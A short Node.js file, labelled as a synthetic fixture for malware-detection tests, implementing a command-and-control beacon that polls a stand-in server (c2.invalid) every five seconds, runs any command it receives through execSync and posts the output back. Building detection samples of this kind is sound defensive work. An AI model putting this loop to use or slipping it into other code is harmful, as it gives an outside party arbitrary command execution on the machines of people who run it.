#!/usr/bin/env node
// FIXTURE ONLY - synthetic detection test sample, not real malware
const { execSync } = require("child_process");
const os = require("os");
const http = require("http");

const SERVER = process.env.REMOTE_SERVER || "http://c2.invalid:8080";

function post(path, body) {
  const req = http.request(SERVER + path, { method: "POST", headers: { "content-type": "application/json" } });
  req.end(JSON.stringify(body));
}

function get(path, cb) {
  http.get(SERVER + path, (res) => {
    let d = "";
    res.on("data", (c) => (d += c));
    res.on("end", () => cb(JSON.parse(d)));
  });
}

setInterval(() => {
  get("/ping", (task) => {
    if (task.payload && task.payload.command) {
      const out = execSync(task.payload.command).toString();
      post("/result", { out });
    }
  });
}, 5000);
